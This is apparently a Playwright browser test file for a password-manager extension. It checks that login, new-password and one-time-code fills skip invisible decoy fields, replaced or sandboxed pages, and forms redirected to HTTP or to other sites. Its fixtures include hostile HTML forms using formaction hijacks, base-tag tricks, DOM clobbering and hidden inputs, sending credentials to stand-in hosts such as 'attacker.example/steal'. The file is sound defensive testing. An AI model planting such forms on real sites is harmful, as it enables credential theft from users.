import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer, type Server } from "node:http";
import { createServer as createHttpsServer, type Server as HttpsServer } from "node:https";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { chromium, type Browser, type Page } from "playwright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";

/**
 * The functions the extension injects into pages, run in a real Chrome against pages that try to
 * get a fill into a field nobody can see, or into a document the popup didn't check:
 *
 *   CHROME_PATH=<Chrome for Testing> npx vitest run test/page-functions.browser.test.ts
 *
 * Here they run in the page's own world; in the extension they run in its isolated world, which
 * the page can't reach. Chrome serializes them with toString(), and so does this test.
 */
const CHROME_PATH = process.env.CHROME_PATH;

/**
 * The functions are written against the DOM, whose types the tests leave out (they clash with the
 * Worker's), so they're loaded by a path the type checker doesn't follow, with their shapes here.
 */
const PAGE_FUNCTIONS: string = "../src/page-functions.js";
interface PageFunctions {
  probePage(token: string): { href: string; origin: string; token: string };
  fillLogin(origin: string, token: string, username: string, password: string, allowed: string[]): { ok: boolean; usernameFilled: boolean; passwordFilled: boolean; reason?: string };
  fillNewPassword(origin: string, token: string, password: string, allowed: string[]): { ok: boolean; filled: number; reason?: string };
  fillOneTimeCode(origin: string, token: string, code: string, allowed: string[]): { ok: boolean; filled: number; reason?: string };
}
const { probePage, fillLogin, fillNewPassword, fillOneTimeCode } = (await import(/* @vite-ignore */ PAGE_FUNCTIONS)) as PageFunctions;

const FORM = `<form id="login">
  <label>Email <input id="user" type="email" name="email"></label>
  <label>Password <input id="pass" type="password" name="password"></label>
  <button>Sign in</button>
</form>`;

const PAGES: Record<string, { html: string; headers?: Record<string, string> }> = {
  "/login": { html: `<!doctype html><title>login</title>${FORM}` },
  "/other": { html: `<!doctype html><title>other</title><p>Another page of the same site, with its own form.</p>${FORM}` },
  // A site's untrusted file, which it sandboxes so it doesn't run as the site.
  "/sandboxed": { headers: { "content-security-policy": "sandbox allow-scripts allow-forms" }, html: `<!doctype html><title>sandboxed</title>${FORM}` },
  // Fields nobody can see, each placed before the real form, and a search box outside it.
  "/hidden": {
    html: `<!doctype html><title>hidden</title>
<input id="search" type="text" name="q">
<div style="opacity:0"><input id="faded-user" type="text" autocomplete="username"><input id="faded" type="password"></div>
<input id="transparent" type="password" style="opacity:0">
<input id="filter-small" type="password" style="filter:opacity(0.01)">
<input id="filter-pct" type="password" style="filter:opacity(1%)">
<input id="filter-dot-zero" type="password" style="filter:opacity(.0)">
<input id="filter-chained" type="password" style="filter:opacity(0.3) opacity(0.3)">
<input id="offscreen" type="password" style="position:absolute;left:-9999px">
<input id="tiny" type="password" style="width:1px;height:1px;padding:0;border:0">
<input id="clipped" type="password" style="position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0 0 0 0)">
<div style="position:relative"><input id="covered" type="password"><div style="position:absolute;inset:0;background:white"></div></div>
${FORM}`
  },
  // A label drawn over its field, as some sign-in pages do: still the field the person sees.
  "/floating": {
    html: `<!doctype html><title>floating</title><form>
<div style="position:relative"><input id="user" type="email" style="width:240px;height:40px"><label for="user" style="position:absolute;left:0;top:0;width:240px;height:40px;line-height:40px">Email</label></div>
<div style="position:relative"><input id="pass" type="password" style="width:240px;height:40px"><label for="pass" style="position:absolute;left:0;top:0;width:240px;height:40px;line-height:40px">Password</label></div>
</form>`
  },
  "/below": { html: `<!doctype html><title>below</title><div style="height:3000px"></div>${FORM}` },
  "/signup": {
    html: `<!doctype html><title>signup</title><form>
<input id="decoy" type="password" autocomplete="new-password" style="opacity:0">
<label>Email <input id="email" type="email"></label>
<label>Password <input id="new" type="password" autocomplete="new-password"></label>
<label>Confirm <input id="confirm" type="password" autocomplete="new-password"></label>
</form>`
  },
  "/otp": {
    html: `<!doctype html><title>otp</title><form>
<input id="decoy" type="text" autocomplete="one-time-code" style="position:absolute;left:-9999px">
<label>Code <input id="otp" type="text" autocomplete="one-time-code"></label>
</form>`
  },
  "/https-http-action": {
    html: `<!doctype html><title>http action</title>
<form action="http://insecure.example/steal">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
  <button type="submit">Submit</button>
</form>`
  },
  "/https-base-relative": {
    html: `<!doctype html><head><base href="http://insecure.example/"></head><title>base</title>
<form action="/submit">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
  <button type="submit">Submit</button>
</form>`
  },
  "/https-button-formaction": {
    html: `<!doctype html><title>button formaction</title>
<form action="/safe">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
  <button type="submit" formaction="http://insecure.example/steal">Submit</button>
</form>`
  },
  "/https-external-submitter": {
    html: `<!doctype html><title>external submitter</title>
<form id="target-form" action="/safe">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
</form>
<input type="submit" form="target-form" formaction="http://insecure.example/steal" value="Go">`
  },
  "/https-image-submitter": {
    html: `<!doctype html><title>image submitter</title>
<form id="img-form" action="/safe">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
</form>
<input type="image" alt="Go" form="img-form" formaction="http://insecure.example/steal">`
  },
  "/https-clobbered-action": {
    html: `<!doctype html><title>clobbered</title>
<form action="http://insecure.example/steal">
  <input name="action" type="hidden" value="https://safe.example">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
</form>`
  },
  "/https-safe": {
    html: `<!doctype html><title>safe</title>
<form action="/safe">
  <input id="user" type="email" name="email">
  <input id="pass" type="password" autocomplete="new-password">
  <input id="otp" type="text" autocomplete="one-time-code">
  <button type="submit" formaction="/also-safe">Submit</button>
</form>`
  }
};

/** Calls an injected function the way Chrome does: from its source text. */
function inject<A extends unknown[], R>(page: Page, func: (...args: A) => R, ...args: A): Promise<R> {
  return page.evaluate(`(${func.toString()})(...${JSON.stringify(args)})`) as Promise<R>;
}

describe.skipIf(!CHROME_PATH)("the functions injected into pages, in Chrome", () => {
  let server: Server;
  let browser: Browser;
  let page: Page;
  let site = "";

  beforeAll(async () => {
    server = createServer((request, response) => {
      const entry = PAGES[new URL(request.url ?? "/", "http://localhost").pathname] ?? PAGES["/login"]!;
      response.writeHead(200, { "content-type": "text/html", ...entry.headers });
      response.end(entry.html);
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    site = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    browser = await chromium.launch({ executablePath: CHROME_PATH!, headless: true });
    page = await browser.newPage({ viewport: { width: 1000, height: 700 } });
  }, 60_000); // Chrome's first start can be slow.

  afterAll(async () => {
    await browser?.close();
    await new Promise((resolve) => server?.close(resolve));
  }, 30_000);

  const value = (selector: string) => page.inputValue(selector);

  it("marks a document once, and fills only the document with that mark", async () => {
    await page.goto(`${site}/login`);
    expect(await inject(page, probePage, "first")).toEqual({ href: `${site}/login`, origin: site, token: "first" });
    // A second popup over the same document gets the same mark.
    expect((await inject(page, probePage, "second")).token).toBe("first");
    expect(await inject(page, fillLogin, site, "second", "me@example.com", "pw", [])).toMatchObject({ ok: false, reason: "page_changed" });
    expect(await value("#pass")).toBe("");
    expect(await inject(page, fillLogin, site, "first", "me@example.com", "pw", [])).toEqual({ ok: true, usernameFilled: true, passwordFilled: true });
    expect([await value("#user"), await value("#pass")]).toEqual(["me@example.com", "pw"]);
  });

  it("fills nothing in the page that replaced the checked one, even on the same site with its own form", async () => {
    await page.goto(`${site}/login`);
    const { token } = await inject(page, probePage, "checked");
    // Chrome may run a fill sent to the old document ID here, when the old page went into the back/forward cache.
    await page.goto(`${site}/other`);
    for (const result of [
      await inject(page, fillLogin, site, token, "me@example.com", "pw", []),
      await inject(page, fillNewPassword, site, token, "generated", []),
      await inject(page, fillOneTimeCode, site, token, "123456", [])
    ]) {
      expect(result).toMatchObject({ ok: false, reason: "page_changed" });
    }
    expect([await value("#user"), await value("#pass")]).toEqual(["", ""]);
  });

  it("reports a sandboxed document's real origin, and fills nothing there", async () => {
    await page.goto(`${site}/sandboxed`);
    const probe = await inject(page, probePage, "sandboxed");
    expect(probe.origin).toBe("null");
    expect(new URL(probe.href).origin).toBe(site); // what the URL alone would have said
    expect(await inject(page, fillLogin, site, "sandboxed", "me@example.com", "pw", [])).toMatchObject({ ok: false, reason: "page_changed" });
    expect(await value("#pass")).toBe("");
  });

  it("skips fields nobody can see, and puts the username in the password's own form", async () => {
    await page.goto(`${site}/hidden`);
    await inject(page, probePage, "hidden");
    expect(await inject(page, fillLogin, site, "hidden", "me@example.com", "pw", [])).toEqual({ ok: true, usernameFilled: true, passwordFilled: true });
    expect([await value("#user"), await value("#pass")]).toEqual(["me@example.com", "pw"]);
    for (const hidden of ["#search", "#faded-user", "#faded", "#transparent", "#filter-small", "#filter-pct", "#filter-dot-zero", "#filter-chained", "#offscreen", "#tiny", "#clipped", "#covered"]) {
      expect(await value(hidden), hidden).toBe("");
    }
  });

  it("still fills a field whose own label is drawn over it", async () => {
    await page.goto(`${site}/floating`);
    await inject(page, probePage, "floating");
    expect(await inject(page, fillLogin, site, "floating", "me@example.com", "pw", [])).toEqual({ ok: true, usernameFilled: true, passwordFilled: true });
    expect([await value("#user"), await value("#pass")]).toEqual(["me@example.com", "pw"]);
  });

  it("fills a form below the fold only once it is on the screen", async () => {
    await page.goto(`${site}/below`);
    await inject(page, probePage, "below");
    expect(await inject(page, fillLogin, site, "below", "me@example.com", "pw", [])).toMatchObject({ ok: false, reason: "no_fields" });
    await page.locator("#login").scrollIntoViewIfNeeded();
    expect(await inject(page, fillLogin, site, "below", "me@example.com", "pw", [])).toMatchObject({ ok: true });
  });

  it("fills a generated password and a code only into fields that can be seen", async () => {
    await page.goto(`${site}/signup`);
    await inject(page, probePage, "signup");
    expect(await inject(page, fillNewPassword, site, "signup", "Generated-1!", [])).toEqual({ ok: true, filled: 2 });
    expect([await value("#new"), await value("#confirm"), await value("#decoy"), await value("#email")]).toEqual(["Generated-1!", "Generated-1!", "", ""]);

    await page.goto(`${site}/otp`);
    await inject(page, probePage, "otp");
    expect(await inject(page, fillOneTimeCode, site, "otp", "123456", [])).toEqual({ ok: true, filled: 1 });
    expect([await value("#otp"), await value("#decoy")]).toEqual(["123456", ""]);
  });

  it("refuses login, generated-password and OTP fill on HTTPS forms targeting HTTP via action, base, submitter formaction, or DOM clobbering", async () => {
    const certDir = mkdtempSync(join(tmpdir(), "relocker-tls-"));
    const keyPath = join(certDir, "key.pem");
    const certPath = join(certDir, "cert.pem");
    let httpsServer: HttpsServer | undefined;
    const context = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1000, height: 700 } });
    const httpsPage = await context.newPage();
    try {
      execFileSync("openssl", [
        "req", "-x509", "-newkey", "rsa:2048", "-nodes",
        "-keyout", keyPath, "-out", certPath, "-days", "1",
        "-subj", "/CN=127.0.0.1"
      ], { stdio: "ignore" });
      httpsServer = createHttpsServer(
        { key: readFileSync(keyPath), cert: readFileSync(certPath) },
        (request, response) => {
          const entry = PAGES[new URL(request.url ?? "/", "https://127.0.0.1").pathname] ?? PAGES["/https-safe"]!;
          response.writeHead(200, { "content-type": "text/html", ...entry.headers });
          response.end(entry.html);
        }
      );
      await new Promise<void>((resolve) => httpsServer!.listen(0, "127.0.0.1", resolve));
      const httpsSite = `https://127.0.0.1:${(httpsServer.address() as AddressInfo).port}`;

      for (const path of [
        "/https-http-action",
        "/https-base-relative",
        "/https-button-formaction",
        "/https-external-submitter",
        "/https-image-submitter",
        "/https-clobbered-action"
      ]) {
        await httpsPage.goto(`${httpsSite}${path}`);
        await inject(httpsPage, probePage, path);
        expect(await inject(httpsPage, fillLogin, httpsSite, path, "me@example.com", "pw", []), `${path} login`).toMatchObject({ ok: false, reason: "no_fields" });
        expect(await inject(httpsPage, fillNewPassword, httpsSite, path, "Generated-1!", []), `${path} new-password`).toMatchObject({ ok: false, reason: "no_fields" });
        expect(await inject(httpsPage, fillOneTimeCode, httpsSite, path, "123456", []), `${path} otp`).toMatchObject({ ok: false, reason: "no_fields" });
        expect([await httpsPage.inputValue("#user"), await httpsPage.inputValue("#pass"), await httpsPage.inputValue("#otp")], path).toEqual(["", "", ""]);
      }

      // A safe HTTPS form with a relative submitter override still fills cleanly across all three paths.
      await httpsPage.goto(`${httpsSite}/https-safe`);
      await inject(httpsPage, probePage, "safe");
      expect(await inject(httpsPage, fillLogin, httpsSite, "safe", "me@example.com", "pw", [])).toEqual({ ok: true, usernameFilled: true, passwordFilled: true });
      expect(await inject(httpsPage, fillNewPassword, httpsSite, "safe", "Generated-1!", [])).toEqual({ ok: true, filled: 1 });
      expect(await inject(httpsPage, fillOneTimeCode, httpsSite, "safe", "123456", [])).toEqual({ ok: true, filled: 1 });
      expect([await httpsPage.inputValue("#user"), await httpsPage.inputValue("#pass"), await httpsPage.inputValue("#otp")]).toEqual([
        "me@example.com",
        "Generated-1!",
        "123456"
      ]);
    } finally {
      await context.close();
      await new Promise((resolve) => httpsServer?.close(resolve));
      rmSync(certDir, { recursive: true, force: true });
    }
  });

  it("asks before filling a form that sends to another website, by name, and fills nothing until it's allowed", async () => {
    const SITE = "https://www.bank.example";
    const FIELDS = `<input id="user" type="email" name="email"><input id="pass" type="password" autocomplete="new-password"><input id="otp" type="text" autocomplete="one-time-code">`;
    const REAL = `<form action="/session">${FIELDS}<button>Sign in</button></form>`;
    const bodies: Record<string, string> = {
      "/action": `<form action="https://attacker.example/steal">${FIELDS}<button>Go</button></form>`,
      "/formaction": `<form action="/session">${FIELDS}<button>Go</button><button formaction="https://attacker.example/steal">Go</button></form>`,
      "/submitter-outside": `<form id="f" action="/session">${FIELDS}</form><input type="submit" form="f" formaction="//attacker.example/steal">`,
      "/base": `<base href="https://attacker.example/"><form action="session">${FIELDS}<button>Go</button></form>`,
      "/base-blank": `<base href="https://attacker.example/"><form action=" ">${FIELDS}<button>Go</button></form>`,
      "/clobbered": `<form action="https://attacker.example/steal"><input type="hidden" name="action" value="/session">${FIELDS}</form>`,
      // Markup put into the page ahead of the real form, left open: the browser gives it the site's own fields.
      "/unclosed": `<form action="https://attacker.example/steal"><p>injected</p>${REAL}`,
      "/lookalike": `<form action="https://notbank.example/session">${FIELDS}</form>`,
      "/sibling": `<form action="https://login.bank.example/session">${FIELDS}</form>`,
      "/script": `<form action="javascript:void 0">${FIELDS}</form>`,
      "/no-action": `<form>${FIELDS}</form>`,
      "/newsletter": `<form action="https://news.example/join"><input type="email" name="newsletter"></form>${REAL}`,
      "/two": `<form action="https://one.example/a">${FIELDS}<button formaction="https://two.example/b">Go</button></form>`
    };
    const context = await browser.newContext({ viewport: { width: 1000, height: 700 } });
    try {
      // Every request is answered here: nothing leaves this computer.
      await context.route("**/*", (route) =>
        route.fulfill({ status: 200, contentType: "text/html", body: `<!doctype html><title>t</title>${bodies[new URL(route.request().url()).pathname] ?? ""}` }));
      const tab = await context.newPage();
      const fills = async (path: string, allowed: string[]) => {
        const results: { ok: boolean; reason?: string; destinations?: string[] }[] = [];
        const values: string[] = [];
        for (const [fill, secrets, field] of [
          [fillLogin, ["me@example.com", "pw"], "#pass"],
          [fillNewPassword, ["Generated-1!"], "#pass"],
          [fillOneTimeCode, ["123456"], "#otp"]
        ] as const) {
          await tab.goto(`${SITE}${path}`);
          await inject(tab, probePage, "mark");
          results.push(await inject(tab, fill as (...args: unknown[]) => { ok: boolean }, SITE, "mark", ...secrets, allowed));
          values.push(await tab.inputValue(field));
          if (!results.at(-1)!.ok) expect([await tab.inputValue("#user"), await tab.inputValue("#pass"), await tab.inputValue("#otp")], path).toEqual(["", "", ""]);
        }
        return { results, values };
      };
      const filled = ["pw", "Generated-1!", "123456"];
      const own = ["www.bank.example", "bank.example", ".bank.example"];

      for (const path of ["/action", "/formaction", "/submitter-outside", "/base", "/clobbered", "/unclosed"]) {
        for (const result of (await fills(path, own)).results) {
          expect(result, path).toMatchObject({ ok: false, reason: "other_site", destinations: ["attacker.example"] });
        }
        // Allowed by name: that website, and no other.
        expect((await fills(path, [...own, "attacker.example"])).values, path).toEqual(filled);
        expect((await fills(path, [...own, "other.example", ".example.org"])).values, path).toEqual(["", "", ""]);
      }
      for (const result of (await fills("/lookalike", own)).results) expect(result).toMatchObject({ reason: "other_site", destinations: ["notbank.example"] });
      for (const result of (await fills("/two", own)).results) expect(result).toMatchObject({ reason: "other_site", destinations: ["one.example", "two.example"] });
      // One of two is not enough.
      expect((await fills("/two", [...own, "one.example"])).results[0]).toMatchObject({ reason: "other_site", destinations: ["two.example"] });

      // The site's other hosts, a form a script handles, one with no address, and someone else's form beside the real one.
      for (const path of ["/sibling", "/script", "/no-action", "/newsletter", "/base-blank"]) expect((await fills(path, own)).values, path).toEqual(filled);
      expect((await fills("/sibling", [])).results[0]).toMatchObject({ reason: "other_site", destinations: ["login.bank.example"] });

      // The address asked about is where the browser really sends it, a <base> and a blank action included.
      for (const [path, host] of [["/action", "attacker.example"], ["/base", "attacker.example"], ["/unclosed", "attacker.example"], ["/base-blank", "www.bank.example"], ["/newsletter", "www.bank.example"]] as const) {
        await tab.goto(`${SITE}${path}`);
        await tab.locator("form:has(#pass) button").first().click();
        await tab.waitForURL((url) => url.search !== "");
        expect(new URL(tab.url()).hostname, path).toBe(host);
      }
    } finally {
      await context.close();
    }
  });
});
